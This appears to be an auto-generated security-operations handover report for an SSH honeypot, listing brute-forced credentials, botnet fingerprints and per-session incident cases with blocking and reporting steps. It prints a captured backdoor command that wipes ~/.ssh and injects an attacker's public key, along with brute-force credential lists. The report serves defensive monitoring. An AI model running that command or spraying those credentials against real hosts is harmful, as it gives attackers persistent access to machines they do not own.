# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-05 |
| **Generated At** | 2026-12-05T05:04:25Z |
| **Shift Time** | 05:04 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **169** |
| Confirmed Threats | **159** |
| False Positives Filtered | **10** (5.9%) |
| Unique Attacker IPs | **70** |
| Countries of Origin | **26** |
| High Severity Cases | **112** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **57** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **449** |
| Unique Credential Pairs | **357** |
| Unique Usernames | **172** |
| Unique Passwords | **322** |
| Successful Auth Pairs | **424** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 68 |
| `admin` | 28 |
| `user` | 16 |
| `debian` | 15 |
| `support` | 8 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `admin` | 15 |
| `1234` | 12 |
| `password` | 10 |
| `123456` | 8 |
| `support` | 8 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `support` | `support` | 8 |
| `telecomadmin` | `admintelecom` | 6 |
| `sshd` | `admin` | 6 |
| `admin` | `admin` | 6 |
| `admin` | `admin123!@#` | 5 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `admin` | `password` | `195.178.110.217` | 2026-12-05T00:01:00 |
| `root3` | `QrDLNid9UcZ7` | `103.179.95.103` | 2026-12-05T00:01:20 |
| `supervisor` | `1234` | `193.187.110.158` | 2026-12-05T00:01:30 |
| `admin` | `qwerty` | `195.178.110.217` | 2026-12-05T00:02:19 |
| `root` | `0` | `80.94.95.115` | 2026-12-05T00:02:33 |
| `root` | `horace@1234` | `31.59.120.158` | 2026-12-05T00:03:01 |
| `GET / HTTP/1.1` | `Host: 129.80.119.236:2323` | `35.203.211.227` | 2026-12-05T00:03:09 |
| `user` | `P@$$word123` | `10.0.0.73` | 2026-12-05T00:03:18 |
| `administrator` | `123456` | `195.178.110.217` | 2026-12-05T00:03:35 |
| `administrator` | `P@ssw0rd` | `195.178.110.217` | 2026-12-05T00:04:50 |
| `administrator` | `administrator` | `195.178.110.217` | 2026-12-05T00:06:04 |
| `administrator` | `administrator123` | `195.178.110.217` | 2026-12-05T00:07:21 |
| `administrator` | `passw0rd` | `195.178.110.217` | 2026-12-05T00:08:36 |
| `support` | `support` | `176.53.159.196` | 2026-12-05T00:08:38 |
| `root` | `0` | `10.0.0.73` | 2026-12-05T00:09:11 |
| `administrator` | `password` | `195.178.110.217` | 2026-12-05T00:09:53 |
| `root` | `pgj-heu05HQM=bMvz` | `138.226.239.234` | 2026-12-05T00:09:55 |
| `ansible` | `123456` | `195.178.110.217` | 2026-12-05T00:11:11 |
| `ansible` | `ansible` | `195.178.110.217` | 2026-12-05T00:12:28 |
| `root` | `pgj-heu05HQM=bMvz` | `80.94.95.116` | 2026-12-05T00:12:56 |
_… 404 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **169** |
| Sessions with Fingerprint | **19** |
| Unique HASSH Fingerprints | **19** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 94 |
| libssh | 24 |
| OpenSSH | 3 |
| Unknown | 3 |
| PuTTY | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 68 | 3 |
| `16443846184e...` | Generic scanner | 15 | 10 |
| `1f2f2f9b0a73...` | Mirai/variant | 12 | 4 |
| `03a80b21afa8...` | Modern SSH client | 8 | 3 |
| `7d01d047ace6...` | Mirai/variant | 3 | 2 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 68 | 3 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 15 | 10 | Generic scanner |
| `1f2f2f9b0a73...` | libssh | 12 | 4 | Mirai/variant |
| `03a80b21afa8...` | libssh | 8 | 3 | Modern SSH client |
| `7d01d047ace6...` | Go SSH scanner | 3 | 2 | Mirai/variant |
| `eff4c24daffc...` | Go SSH scanner | 2 | 1 | Modern SSH client |
| `bc3aee897af7...` | OpenSSH | 2 | 2 | Mirai/variant |
| `98f63c4d9c87...` | Go SSH scanner | 2 | 2 | Generic scanner |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **72** |
| Campaign Clusters | **1** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 6 | 4 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `121.227.31.13`, `179.176.210.17`, `121.229.9.110`, `49.37.214.53`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **70** |
| Unique ASNs | **32** |
| High-Risk ASNs | **27** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 23 | HIGH |
| `AS396982` | Google LLC | 6 | LOW |
| `AS398324` | Censys, Inc. | 4 | HIGH |
| `AS4134` | CHINANET BACKBONE | 3 | HIGH |
| `AS8075` | Microsoft Corporation | 2 | HIGH |
| `AS8193` | "Uzbektelekom" Joint Stock Company | 2 | HIGH |
| `AS4766` | Korea Telecom | 2 | HIGH |
| `AS15169` | Google LLC | 2 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (111)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-2d0063fa6b27

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:00 |
| **Last Seen** | 2026-12-05 00:01 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_39ac5cb5a0bd5983fc3971b96863e856_small_control'"'"' '"'"'check_39ac5cb5a0bd5983fc3971b96863e856'"'"'', printf '\n%s|%s\n' 'check_39ac5cb5a0bd5983fc3971b96863e856_small_control' 'check_39ac5cb5a0bd5983fc3971b96863e856', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_39ac5cb5a0bd5983fc3971b96863e856_small_math'"'"' "$((807*941+21))"', (807*941+21, printf '\n%s|%s\n' 'check_39ac5cb5a0bd5983fc3971b96863e856_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:00:58` | `cowrie.session.connect` |
| `2026-12-05 00:00:58` | `cowrie.client.version` |
| `2026-12-05 00:00:58` | `cowrie.client.kex` |
| `2026-12-05 00:01:00` | `cowrie.login.success` |
| `2026-12-05 00:01:02` | `cowrie.client.size` |
| `2026-12-05 00:01:03` | `cowrie.session.params` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| `2026-12-05 00:01:03` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-43b7eb351072

| Field | Detail |
|---|---|
| **Source IP** | `103.179.95[.]103` |
| **First Seen** | 2026-12-05 00:01 |
| **Last Seen** | 2026-12-05 00:01 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:01:16` | `cowrie.session.connect` |
| `2026-12-05 00:01:16` | `cowrie.client.version` |
| `2026-12-05 00:01:17` | `cowrie.client.kex` |
| `2026-12-05 00:01:20` | `cowrie.login.success` |
| `2026-12-05 00:01:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.179.95[.]103` to AbuseIPDB if not already reported
- [ ] Block `103.179.95[.]103` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e91af43b6d51

| Field | Detail |
|---|---|
| **Source IP** | `193.187.110[.]158` |
| **First Seen** | 2026-12-05 00:01 |
| **Last Seen** | 2026-12-05 00:01 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:01:29` | `cowrie.session.connect` |
| `2026-12-05 00:01:29` | `cowrie.client.version` |
| `2026-12-05 00:01:30` | `cowrie.client.kex` |
| `2026-12-05 00:01:30` | `cowrie.login.success` |
| `2026-12-05 00:01:30` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:01:30` | `cowrie.direct-tcpip.ja4h` |
| `2026-12-05 00:01:30` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:01:30` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.187.110[.]158` to AbuseIPDB if not already reported
- [ ] Block `193.187.110[.]158` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ce93a466adb7

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:02 |
| **Last Seen** | 2026-12-05 00:02 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_0480d85834501af3fd433ec95cff293e_small_control'"'"' '"'"'check_0480d85834501af3fd433ec95cff293e'"'"'', printf '\n%s|%s\n' 'check_0480d85834501af3fd433ec95cff293e_small_control' 'check_0480d85834501af3fd433ec95cff293e', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_0480d85834501af3fd433ec95cff293e_small_math'"'"' "$((156*880+86))"', (156*880+86, printf '\n%s|%s\n' 'check_0480d85834501af3fd433ec95cff293e_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:02:17` | `cowrie.session.connect` |
| `2026-12-05 00:02:18` | `cowrie.client.version` |
| `2026-12-05 00:02:18` | `cowrie.client.kex` |
| `2026-12-05 00:02:19` | `cowrie.login.success` |
| `2026-12-05 00:02:20` | `cowrie.client.size` |
| `2026-12-05 00:02:21` | `cowrie.session.params` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| `2026-12-05 00:02:21` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-030eb8c519e3

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]115` |
| **First Seen** | 2026-12-05 00:02 |
| **Last Seen** | 2026-12-05 00:02 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:02:30` | `cowrie.session.connect` |
| `2026-12-05 00:02:32` | `cowrie.client.version` |
| `2026-12-05 00:02:32` | `cowrie.client.kex` |
| `2026-12-05 00:02:33` | `cowrie.login.success` |
| `2026-12-05 00:02:34` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:02:34` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:02:34` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:02:34` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]115` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]115` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-01d7c7edd6ba

| Field | Detail |
|---|---|
| **Source IP** | `31.59.120[.]158` |
| **First Seen** | 2026-12-05 00:02 |
| **Last Seen** | 2026-12-05 00:03 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `hostname` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:02:58` | `cowrie.session.connect` |
| `2026-12-05 00:02:59` | `cowrie.client.version` |
| `2026-12-05 00:02:59` | `cowrie.client.kex` |
| `2026-12-05 00:03:01` | `cowrie.login.success` |
| `2026-12-05 00:03:02` | `cowrie.session.params` |
| `2026-12-05 00:03:02` | `cowrie.command.input` |
| `2026-12-05 00:03:02` | `cowrie.log.closed` |
| `2026-12-05 00:03:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `31.59.120[.]158` to AbuseIPDB if not already reported
- [ ] Block `31.59.120[.]158` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-63be6c42a3b7

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:03 |
| **Last Seen** | 2026-12-05 00:03 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f8bb4d58ac8545db1f80f3b1c290f59e_small_control'"'"' '"'"'check_f8bb4d58ac8545db1f80f3b1c290f59e'"'"'', printf '\n%s|%s\n' 'check_f8bb4d58ac8545db1f80f3b1c290f59e_small_control' 'check_f8bb4d58ac8545db1f80f3b1c290f59e', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f8bb4d58ac8545db1f80f3b1c290f59e_small_math'"'"' "$((865*972+44))"', (865*972+44, printf '\n%s|%s\n' 'check_f8bb4d58ac8545db1f80f3b1c290f59e_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:03:33` | `cowrie.session.connect` |
| `2026-12-05 00:03:34` | `cowrie.client.version` |
| `2026-12-05 00:03:34` | `cowrie.client.kex` |
| `2026-12-05 00:03:35` | `cowrie.login.success` |
| `2026-12-05 00:03:37` | `cowrie.client.size` |
| `2026-12-05 00:03:37` | `cowrie.session.params` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| `2026-12-05 00:03:38` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-719417723556

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:04 |
| **Last Seen** | 2026-12-05 00:04 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5c9927c3248310deee303c0dee1f1bbc_small_control'"'"' '"'"'check_5c9927c3248310deee303c0dee1f1bbc'"'"'', printf '\n%s|%s\n' 'check_5c9927c3248310deee303c0dee1f1bbc_small_control' 'check_5c9927c3248310deee303c0dee1f1bbc', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5c9927c3248310deee303c0dee1f1bbc_small_math'"'"' "$((775*270+38))"', (775*270+38, printf '\n%s|%s\n' 'check_5c9927c3248310deee303c0dee1f1bbc_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:04:48` | `cowrie.session.connect` |
| `2026-12-05 00:04:49` | `cowrie.client.version` |
| `2026-12-05 00:04:49` | `cowrie.client.kex` |
| `2026-12-05 00:04:50` | `cowrie.login.success` |
| `2026-12-05 00:04:51` | `cowrie.client.size` |
| `2026-12-05 00:04:52` | `cowrie.session.params` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| `2026-12-05 00:04:53` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2d35cd59d46b

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:06 |
| **Last Seen** | 2026-12-05 00:06 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5215a358d89c579832ad3e9055c9fcca_small_control'"'"' '"'"'check_5215a358d89c579832ad3e9055c9fcca'"'"'', printf '\n%s|%s\n' 'check_5215a358d89c579832ad3e9055c9fcca_small_control' 'check_5215a358d89c579832ad3e9055c9fcca', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5215a358d89c579832ad3e9055c9fcca_small_math'"'"' "$((77*195+62))"', (77*195+62, printf '\n%s|%s\n' 'check_5215a358d89c579832ad3e9055c9fcca_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:06:02` | `cowrie.session.connect` |
| `2026-12-05 00:06:03` | `cowrie.client.version` |
| `2026-12-05 00:06:03` | `cowrie.client.kex` |
| `2026-12-05 00:06:04` | `cowrie.login.success` |
| `2026-12-05 00:06:06` | `cowrie.client.size` |
| `2026-12-05 00:06:06` | `cowrie.session.params` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| `2026-12-05 00:06:07` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6e33fec2cb5f

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:07 |
| **Last Seen** | 2026-12-05 00:07 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b89e856394b3e33c0daee0b661f8430e_small_control'"'"' '"'"'check_b89e856394b3e33c0daee0b661f8430e'"'"'', printf '\n%s|%s\n' 'check_b89e856394b3e33c0daee0b661f8430e_small_control' 'check_b89e856394b3e33c0daee0b661f8430e', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b89e856394b3e33c0daee0b661f8430e_small_math'"'"' "$((404*454+24))"', (404*454+24, printf '\n%s|%s\n' 'check_b89e856394b3e33c0daee0b661f8430e_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:07:19` | `cowrie.session.connect` |
| `2026-12-05 00:07:19` | `cowrie.client.version` |
| `2026-12-05 00:07:19` | `cowrie.client.kex` |
| `2026-12-05 00:07:21` | `cowrie.login.success` |
| `2026-12-05 00:07:22` | `cowrie.client.size` |
| `2026-12-05 00:07:23` | `cowrie.session.params` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:23` | `cowrie.command.input` |
| `2026-12-05 00:07:24` | `cowrie.command.input` |
| `2026-12-05 00:07:24` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8a7dc0499634

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:08 |
| **Last Seen** | 2026-12-05 00:08 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a8a666a6fc20164fb4eacb867cc71f2d_small_control'"'"' '"'"'check_a8a666a6fc20164fb4eacb867cc71f2d'"'"'', printf '\n%s|%s\n' 'check_a8a666a6fc20164fb4eacb867cc71f2d_small_control' 'check_a8a666a6fc20164fb4eacb867cc71f2d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a8a666a6fc20164fb4eacb867cc71f2d_small_math'"'"' "$((304*513+10))"', (304*513+10, printf '\n%s|%s\n' 'check_a8a666a6fc20164fb4eacb867cc71f2d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:08:34` | `cowrie.session.connect` |
| `2026-12-05 00:08:35` | `cowrie.client.version` |
| `2026-12-05 00:08:35` | `cowrie.client.kex` |
| `2026-12-05 00:08:36` | `cowrie.login.success` |
| `2026-12-05 00:08:37` | `cowrie.client.size` |
| `2026-12-05 00:08:38` | `cowrie.session.params` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| `2026-12-05 00:08:39` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]217` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]217` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b483666b50c5

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-05 00:08 |
| **Last Seen** | 2026-12-05 00:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:08:37` | `cowrie.session.connect` |
| `2026-12-05 00:08:37` | `cowrie.client.version` |
| `2026-12-05 00:08:38` | `cowrie.client.kex` |
| `2026-12-05 00:08:38` | `cowrie.login.success` |
| `2026-12-05 00:08:38` | `cowrie.direct-tcpip.request` |
| `2026-12-05 00:08:38` | `cowrie.direct-tcpip.data` |
| `2026-12-05 00:08:38` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7485e673c872

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]217` |
| **First Seen** | 2026-12-05 00:09 |
| **Last Seen** | 2026-12-05 00:09 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_359f72306b3875c3b0628f7464e6d1a0_small_control'"'"' '"'"'check_359f72306b3875c3b0628f7464e6d1a0'"'"'', printf '\n%s|%s\n' 'check_359f72306b3875c3b0628f7464e6d1a0_small_control' 'check_359f72306b3875c3b0628f7464e6d1a0', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_359f72306b3875c3b0628f7464e6d1a0_small_math'"'"' "$((767*494+51))"', (767*494+51, printf '\n%s|%s\n' 'check_359f72306b3875c3b0628f7464e6d1a0_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 00:09:51` | `cowrie.session.connect` |
| `2026-12-05 00:09:51` | `cowrie.client.version` |
| `2026-12-05 00:09:51` | `cowrie.client.kex` |
| `2026-12-05 00:09:53` | `cowrie.login.success` |
| `2026-12-05 00:09:54` | `cowrie.client.size` |
| `2026-12-05 00:09:55` | `cowrie.session.params` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
| `2026-12-05 00:09:56` | `cowrie.command.input` |
